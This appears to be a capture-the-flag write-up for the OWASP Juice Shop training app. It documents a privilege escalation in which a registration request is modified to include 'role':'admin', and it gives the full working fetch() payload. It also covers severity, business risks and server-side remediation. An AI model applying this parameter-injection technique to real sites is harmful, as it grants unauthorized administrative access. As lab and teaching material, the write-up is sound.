## methodology

### Steps followed
1. Navigate to the registration page at `/#/register`
2. Open browser DevTools (F12)
3. Fill out the registration form normally
4. Submit the form and intercept the POST request to `/api/Users/` in Network tab
5. Copy the request as fetch command
6. Modify the request body to include `"role":"admin"` and email/password parameters:
    - 
    ```javascript
    fetch("https://ctf.juice.cyber.epitest.eu/api/Users/", { "headers": {
    "accept": "application/json, text/plain, */*",
    "accept-language": "fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7",
    "content-type": "application/json",
    "priority": "u=1, i",
    "sec-ch-ua": "\"Brave\";v=\"143\", \"Chromium\";v=\"143\", \"Not A(Brand\";v=\"24\"",
    "sec-ch-ua-mobile": "?1",
    "sec-ch-ua-platform": "\"Android\"",
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    "sec-gpc": "1"
    },
    "referrer": "https://ctf.juice.cyber.epitest.eu/",
    "body": "{\"email\":\"testadmin@gmail.com\",\"password\":\"testtest\",\"passwordRepeat\":\"testtesttest\",\"role\":\"admin\",\"securityQuestion\":{\"id\":3,\"question\":\"Mother's birth date? (MM/DD/YY)\",\"createdAt\":\"2025-12-17T08:25:58.253Z\",\"updatedAt\":\"2025-12-17T08:25:58.253Z\"},\"securityAnswer\":\"zzfzfzfzf\"}",
    "method": "POST",
    "mode": "cors",
    "credentials": "include"
    });
    ```

7. Execute the modified fetch command in console

### Techniques used
- **Parameter injection**
- **Role manipulation**
- **Client side security bypass**

### Tools used
- Web Browser
- Browser DevTools (Network tab, Console)
- JavaScript fetch API

## vulnerabilities

### Vulnerability type
- **Improper Input Validation**
- **Missing Authorization**
- **Privilege Escalation**

### Affected components
- User Registration API endpoint (`/api/Users/`)
- User role assignment system
- Input validation layer

### Severity level
- **$$\color{#D9534F}{\text{Critical}}$$**: Allows unauthorized privilege escalation to admin role, complete system compromise

## risks

### Business impact
- **Complete system compromise**: Attackers gain administrative privileges
- **Data breach**: Admin access allows access to all sensitive data
- **Account takeover**: Ability to modify any user account
- **Service disruption**: Admin can delete/modify critical data

## actions

### Risk mitigation strategies
- Implement server side role assignment restrictions
- Add logging and monitoring for admin account creation
- Regular security audits of registration endpoints
- Implement rate limiting on registration

### Remediation fixes
- Remove `role` parameter from client accessible fields
- Implement server side whitelist for allowed registration parameters
- Set default role to "customer" on backend
- Require separate admin approval process for role elevation
- Validate and sanitize all input parameters
- Log all registration attempts with suspicious parameters

### Best security practices
- Never trust client provided role/privilege parameters
- Use server side role assignment exclusively
- Implement proper authorization checks for sensitive operations
- Regular penetration testing of authentication endpoints
